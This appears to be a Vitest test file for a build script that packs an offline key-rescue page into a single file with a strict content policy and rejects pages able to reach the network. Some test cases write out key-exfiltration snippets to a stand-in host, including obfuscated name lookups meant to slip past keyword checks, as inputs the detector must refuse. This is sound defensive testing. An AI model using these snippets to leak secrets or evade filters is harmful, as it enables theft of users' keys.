import { afterAll, beforeAll, describe, expect, test } from "vitest";

import { child, fs, nodePath, os, path, root } from "./node";

// build-rescue.mjs makes the offline rescue page one file and refuses a page
// that is not one, or that could ask the network for something. Run here as
// the build runs it, on a stand-in for what vite gives.

const script = path.join(root, "build-rescue.mjs");
const page = fs
    .readFileSync(path.join(root, "rescue.html"), "utf8")
    .replace(
        '<script type="module" src="/src/rescue/entry.ts"></script>',
        '<script type="module" crossorigin src="./assets/rescue-1a2b3c.js"></script>',
    );

// Words a rescue key can hold, and a script's own end, must not trip it
const program =
    'const words = "fetch document open window";\nconst end = "</script>";\nconsole.log(words, end, "$&");\n';

const run = (...args: string[]) => {
    const done = child.spawnSync(nodePath, [script, ...args], {
        encoding: "utf8",
    });
    return { code: done.status, said: `${done.stdout}${done.stderr}` };
};

describe("the offline rescue page's build (B5 stage 2, D68)", () => {
    let folder: string;
    let built: string;
    let out: string;

    const makeBuild = (name: string, files: Record<string, string>) => {
        const at = path.join(folder, name);
        for (const [file, text] of Object.entries(files)) {
            fs.mkdirSync(path.dirname(path.join(at, file)), {
                recursive: true,
            });
            fs.writeFileSync(path.join(at, file), text);
        }
        return at;
    };

    beforeAll(() => {
        folder = fs.mkdtempSync(path.join(os.tmpdir(), "rescue-build-"));
        out = path.join(folder, "rescue.html");
        const from = makeBuild("good", {
            "rescue.html": page,
            "assets/rescue-1a2b3c.js": program,
        });
        expect(run("--from", from, out).code).toEqual(0);
        built = fs.readFileSync(out, "utf8");
    });

    afterAll(() => {
        fs.rmSync(folder, { recursive: true, force: true });
    });

    test("puts the script into the page, whole", () => {
        expect(built).toContain(
            '<script type="module">\nconst words = "fetch document open window";\nconst end = "<\\/script>";\nconsole.log(words, end, "$&");\n</script>',
        );
        expect(built).not.toMatch(/\ssrc\s*=/);
        expect(built).not.toContain("__RESCUE_POLICY__");
    });

    test("writes a policy that names the script and the style by hash", () => {
        const policy =
            /http-equiv="Content-Security-Policy"\s+content="([^"]*)"/.exec(
                built,
            )![1];
        expect(policy).toMatch(
            /^default-src 'none'; script-src 'sha256-[A-Za-z0-9+/]{43}='; style-src 'sha256-[A-Za-z0-9+/]{43}='; connect-src 'none'; img-src 'none'; form-action 'none'; base-uri 'none'$/,
        );
    });

    test("carries the SwapSha logo, drawn in the file, path for path", () => {
        const paths = (text: string) =>
            [...text.matchAll(/\sd="([^"]+)"/g)].map((match) =>
                match[1].replace(/\s+/g, " ").trim(),
            );
        const lockup = fs.readFileSync(
            path.join(root, "public", "swapsha-lockup.svg"),
            "utf8",
        );

        expect(paths(lockup).length).toBeGreaterThan(0);
        expect(paths(built)).toEqual(paths(lockup));
        expect(built).toMatch(/<svg\s+class="logo"/);
        // Drawn, not loaded: no address in the page's markup at all
        expect(built.replace(/<script[\s\S]*<\/script>/, "")).not.toMatch(
            /https?:/,
        );
    });

    test("passes its own check", () => {
        const checked = run("--check", out);
        expect(checked.code).toEqual(0);
        expect(checked.said).toContain("one file");
    });

    test.each([
        [
            "a request",
            (html: string) =>
                html.replace("console.log(", 'fetch("x");console.log('),
        ],
        [
            "a socket",
            (html: string) =>
                html.replace("console.log(", 'new WebSocket("x");console.log('),
        ],
        [
            "leaving the page",
            (html: string) =>
                html.replace("console.log(", 'location.href="x";console.log('),
        ],
        [
            "more code",
            (html: string) =>
                html.replace("console.log(", 'import("x");console.log('),
        ],
        [
            "a changed script",
            (html: string) => html.replace("fetch document", "fetch documents"),
        ],
        [
            "a changed style",
            (html: string) =>
                html.replace("color-scheme: light", "color-scheme: dark"),
        ],
        [
            "a second script",
            (html: string) =>
                html.replace("</body>", "<script>1</script></body>"),
        ],
        [
            "a picture",
            (html: string) =>
                html.replace("<footer>", '<img src="x" /><footer>'),
        ],
        [
            "a link",
            (html: string) =>
                html.replace("<footer>", '<a href="x">x</a><footer>'),
        ],
        [
            "a handler in a tag",
            (html: string) =>
                html.replace(
                    '<main id="rescue">',
                    '<main id="rescue" onclick="x()">',
                ),
        ],
        [
            "a style written into a tag",
            (html: string) =>
                html.replace(
                    '<main id="rescue">',
                    '<main id="rescue" style="color: red">',
                ),
        ],
        [
            "a frame",
            (html: string) =>
                html.replace("<footer>", "<iframe></iframe><footer>"),
        ],
        [
            "a drawing that loads a file",
            (html: string) =>
                html.replace(
                    "<footer>",
                    '<svg><image xlink:href="x" /></svg><footer>',
                ),
        ],
        [
            "a drawing that borrows from outside",
            (html: string) =>
                html.replace(
                    "<footer>",
                    '<svg><use xlink:href="x#y" /></svg><footer>',
                ),
        ],
        [
            "a shape filled from outside",
            (html: string) => html.replace('fill="#f7931a"', 'fill="url(x)"'),
        ],
        [
            "a style that loads",
            (html: string) =>
                html.replace(":root {", "body{background:url(x)} :root {"),
        ],
        [
            "no policy",
            (html: string) =>
                html.replace(
                    'http-equiv="Content-Security-Policy"',
                    'http-equiv="X"',
                ),
        ],
    ])("refuses a page with %s", (_, change) => {
        const changed = change(built);
        expect(changed).not.toEqual(built);
        const file = path.join(folder, "changed.html");
        fs.writeFileSync(file, changed);

        const checked = run("--check", file);
        expect(checked.code).toEqual(1);
        expect(checked.said).toContain("NOT a rescue page that stands alone");
    });

    test.each([
        [
            "two scripts",
            {
                "rescue.html": page,
                "assets/rescue-1a2b3c.js": program,
                "assets/chunk.js": "1",
            },
        ],
        [
            "a stylesheet",
            {
                "rescue.html": page,
                "assets/rescue-1a2b3c.js": program,
                "assets/rescue.css": "a{}",
            },
        ],
        ["no script", { "rescue.html": page }],
    ])("refuses a build with %s, and writes nothing", (name, files) => {
        const target = path.join(folder, `${name}.html`);
        const done = run("--from", makeBuild(name, files), target);
        expect(done.code).toEqual(1);
        expect(done.said).toContain("was not built");
        expect(fs.existsSync(target)).toEqual(false);
    });

    // The second reviewer's finding F (L3): the policy stops requests but
    // not a page that makes
    // a link holding the key and clicks it, and the old search missed it
    // when a name was written in pieces. Each is built as a page of its own
    // and must stop the build with nothing written.
    test.each([
        ["a plain fetch", 'fetch("https://x.invalid/?k=" + key);', "fetch"],
        [
            "a fetch whose name is written in pieces",
            'globalThis["fe" + "tch"]("https://x.invalid/?k=" + key);',
            "a name looked up on the global object",
        ],
        [
            "a link with the key in its address, clicked",
            'const a = document.createElement("a");\na.href = "data:text/plain," + key;\ndocument.body.append(a);\na.click();',
            "createElement",
        ],
        [
            "a link clicked without createElement",
            'const a = document.body.firstElementChild;\na.setAttribute("href", "https://x.invalid/?k=" + key);\na.click();',
            "setAttribute with a name other than aria-*",
        ],
        [
            "a link clicked, found by its attribute",
            'document.querySelector("a").click();',
            "a click",
        ],
        ["an address set on href", "a.href = key;", "href"],
        ["the navigation api", "navigation.navigate(key);", "navigation"],
        ["markup from text", "document.body.innerHTML = key;", "markup"],
        ["code from text", "new Function(key)();", "code made from text"],
        [
            "a computed name on window",
            'window["op" + "en"](key);',
            "a name looked up on the global object",
        ],
        [
            "a computed name on self, optional",
            'self?.["lo" + "cation"] = key;',
            "a name looked up on the global object",
        ],
        ["location", "location = key;", "location"],
        ["window.open", "window.open(key);", "window.open"],
    ])("refuses a script with %s, and writes nothing", (name, code, why) => {
        const target = path.join(folder, `${name}.html`);
        const done = run(
            "--from",
            makeBuild(`bypass ${name}`, {
                "rescue.html": page,
                "assets/rescue-1a2b3c.js": `${program}${code}\n`,
            }),
            target,
        );
        expect(done.code).toEqual(1);
        expect(done.said).toContain("NOT a rescue page that stands alone");
        expect(done.said).toContain(why);
        expect(fs.existsSync(target)).toEqual(false);
    });

    test("allows the aria-current mark the page puts on its steps", () => {
        const target = path.join(folder, "aria.html");
        const done = run(
            "--from",
            makeBuild("aria", {
                "rescue.html": page,
                "assets/rescue-1a2b3c.js": `${program}const p = {};\np.setAttribute("aria-current", "step");\np.removeAttribute("aria-current");\n`,
            }),
            target,
        );
        expect(done.said).not.toContain("NOT a rescue page");
        expect(done.code).toEqual(0);
    });

    test("says what the check is and is not, and prints the file's sha256", () => {
        const said = run("--check", out).said;
        expect(said).toMatch(/makes no requests/);
        expect(said).toMatch(/no navigation code/);
        expect(said).toMatch(/offline/);
        expect(said).toMatch(/sha256 of the file: [0-9a-f]{64}/);
        expect(said).not.toMatch(/cannot send/i);
    });

    // The real page, built by vite from the real source, passes the same check
    test("the page built from the real source passes", () => {
        const into = path.join(folder, "real-build");
        const vite = child.spawnSync(
            nodePath,
            [
                path.join(root, "node_modules", "vite", "bin", "vite.js"),
                "build",
                "--config",
                "vite.rescue.config.mjs",
                "--outDir",
                into,
            ],
            { cwd: root, encoding: "utf8" },
        );
        expect(vite.status).toEqual(0);

        const target = path.join(folder, "real.html");
        const done = run("--from", into, target);
        expect(done.said).not.toContain("NOT a rescue page");
        expect(done.code).toEqual(0);
        expect(done.said).toMatch(/sha256 of the file: [0-9a-f]{64}/);
        expect(fs.existsSync(target)).toEqual(true);
    }, 120_000);

    test("refuses a build whose script asks the network, and writes nothing", () => {
        const target = path.join(folder, "asks.html");
        const done = run(
            "--from",
            makeBuild("asks", {
                "rescue.html": page,
                "assets/rescue-1a2b3c.js": 'fetch("https://example.invalid");',
            }),
            target,
        );
        expect(done.code).toEqual(1);
        expect(done.said).toContain("the script holds fetch");
        expect(fs.existsSync(target)).toEqual(false);
    });
});
